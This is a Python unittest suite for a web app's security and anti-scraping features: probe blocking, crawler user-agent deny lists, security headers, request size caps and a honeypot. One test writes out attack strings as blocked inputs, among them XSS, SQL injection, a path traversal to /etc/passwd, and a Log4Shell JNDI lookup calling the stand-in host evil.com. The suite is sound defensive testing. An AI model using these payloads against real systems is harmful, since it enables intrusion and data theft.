"""
Meridian — Phase 24 Security & Anti-Scraping Tests:
  - Vulnerability probe blocking (/.env, /.git, /wp-login.php, /phpmyadmin)
  - AI training crawler & headless/script scraper blocking (403)
  - Strict allowlisting for Googlebot, Bingbot, WhatsApp, TelegramBot & /health (200)
  - Hardened security headers (HSTS, Permissions-Policy, COOP, X-Permitted-Cross-Domain-Policies)
  - Bulk JSON API limit cap (<= 25) & hardened robots.txt AI disallow directives
"""

import os
import tempfile
import unittest

from fastapi.testclient import TestClient

os.environ["MERIDIAN_TESTING"] = "1"

import app as meridian_app
import db


class TestPhase24SecurityAndAntiScrape(unittest.TestCase):
    def setUp(self):
        self.tmpdir = tempfile.TemporaryDirectory()
        self.db_path = os.path.join(self.tmpdir.name, "phase24.db")
        os.environ["MERIDIAN_DB_PATH"] = self.db_path
        db.init_db(self.db_path)
        meridian_app.reset_rate_limits()
        self.client = TestClient(meridian_app.app)

    def tearDown(self):
        self.tmpdir.cleanup()

    def test_01_vulnerability_probes_rejected_with_404(self):
        for bad_path in ("/.env", "/.git/config", "/wp-login.php", "/wp-admin/install.php", "/phpmyadmin/index.php"):
            resp = self.client.get(bad_path)
            self.assertEqual(resp.status_code, 404, f"Expected 404 for {bad_path}")

    def test_02_scrapers_blocked_while_search_and_social_bots_allowed(self):
        for bad_ua in (
            "Mozilla/5.0 AppleWebKit/537.36 (KHTML, like Gecko); compatible; GPTBot/1.0",
            "CCBot/2.0",
            "Scrapy/2.11.0",
            "python-requests/2.31.0",
            "Mozilla/5.0 HeadlessChrome/120.0.0.0",
            "ClaudeBot/1.0",
            "PerplexityBot/1.0",
        ):
            r = self.client.get("/", headers={"User-Agent": bad_ua})
            self.assertEqual(r.status_code, 403, f"Expected 403 for scraper UA: {bad_ua}")

        # Health endpoint always stays reachable for keepalive/uptime probes
        h = self.client.get("/health", headers={"User-Agent": "python-requests/2.31.0"})
        self.assertEqual(h.status_code, 200)

        # Search engines & social preview crawlers MUST remain 200 OK
        for good_ua in (
            "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)",
            "Mozilla/5.0 (compatible; Bingbot/2.0; +http://www.bing.com/bingbot.htm)",
            "WhatsApp/2.23.20.0",
            "TelegramBot (like TwitterBot)",
            "LinkedInBot/1.0",
        ):
            r = self.client.get("/", headers={"User-Agent": good_ua})
            self.assertEqual(r.status_code, 200, f"Expected 200 for allowed bot UA: {good_ua}")

    def test_03_hardened_security_headers_and_robots_txt(self):
        r = self.client.get("/", headers={"X-Forwarded-Proto": "https"})
        self.assertEqual(r.status_code, 200)
        self.assertIn("max-age=31536000", r.headers.get("strict-transport-security", ""))
        self.assertIn("camera=()", r.headers.get("permissions-policy", ""))
        self.assertEqual(r.headers.get("cross-origin-opener-policy"), "same-origin")
        self.assertEqual(r.headers.get("x-permitted-cross-domain-policies"), "none")
        self.assertEqual(r.headers.get("x-content-type-options"), "nosniff")

        # Bulk API limit capped at 25
        self.assertEqual(self.client.get("/api/v1/dossiers?limit=100").status_code, 422)
        self.assertEqual(self.client.get("/api/v1/dossiers?limit=15").status_code, 200)

        # Hardened robots.txt disallows AI scrapers while keeping Sitemap open
        rb = self.client.get("/robots.txt")
        self.assertEqual(rb.status_code, 200)
        self.assertIn("User-agent: GPTBot", rb.text)
        self.assertIn("User-agent: ClaudeBot", rb.text)
        self.assertIn("User-agent: Scrapy", rb.text)
        self.assertIn("Sitemap:", rb.text)

    def test_04_waf_attack_payloads_methods_size_caps_and_hf_noindex(self):
        # Disallowed HTTP methods rejected with 405
        self.assertEqual(self.client.delete("/").status_code, 405)
        self.assertEqual(self.client.put("/").status_code, 405)

        # Oversized query string rejected with 414
        self.assertEqual(self.client.get("/?q=" + ("a" * 600)).status_code, 414)

        # Oversized POST payload rejected with 413
        self.assertEqual(
            self.client.post("/api/v1/watcher/subscribe", content=b"x" * 70000, headers={"Content-Length": "70000"}).status_code,
            413,
        )

        # SQLi, XSS, LFI, and Log4Shell query patterns blocked with 403
        for attack_url in (
            "/?q=<script>alert(1)</script>",
            "/?q=1%20UNION%20SELECT%20password",
            "/?q=../../etc/passwd",
            "/?q=${jndi:ldap://evil.com/a}",
        ):
            r = self.client.get(attack_url)
            self.assertEqual(r.status_code, 403, f"Expected 403 WAF block for {attack_url}")

        # Direct *.hf.space origin hit receives X-Robots-Tag: noindex, nofollow
        hf_r = self.client.get("/", headers={"Host": "ravi486chauhan-extrovertnerd-geo.hf.space"})
        self.assertEqual(hf_r.headers.get("x-robots-tag"), "noindex, nofollow")

        # RSS/JSON discovery tags removed from HTML & copy attribution active
        home = self.client.get("/")
        self.assertNotIn('rel="alternate" type="application/rss+xml"', home.text)
        self.assertIn("Source: Meridian Geopolitical Intelligence", home.text)

    def test_05_phase26_honeypot_trap_ban_and_robots_disallow(self):
        # Invisible honeypot link present in rendered footer with aria-hidden & tabindex=-1
        home = self.client.get("/")
        self.assertEqual(home.status_code, 200)
        self.assertIn('href="/_internal/archive-dump"', home.text)
        self.assertIn('class="hp-trap"', home.text)
        self.assertIn('aria-hidden="true"', home.text)

        # robots.txt explicitly keeps honest search engines away from /_internal/
        rb = self.client.get("/robots.txt")
        self.assertEqual(rb.status_code, 200)
        self.assertIn("Disallow: /_internal/", rb.text)

        # Hitting the honeypot always returns 403 Forbidden
        trap = self.client.get("/_internal/archive-dump")
        self.assertEqual(trap.status_code, 403)

        # IP ban registry records and clears cleanly
        self.assertFalse(meridian_app._is_ip_banned("203.0.113.55"))
        meridian_app._ban_ip("203.0.113.55", duration_sec=3600.0)
        self.assertTrue(meridian_app._is_ip_banned("203.0.113.55"))
        meridian_app.reset_rate_limits()
        self.assertFalse(meridian_app._is_ip_banned("203.0.113.55"))


if __name__ == "__main__":
    unittest.main()
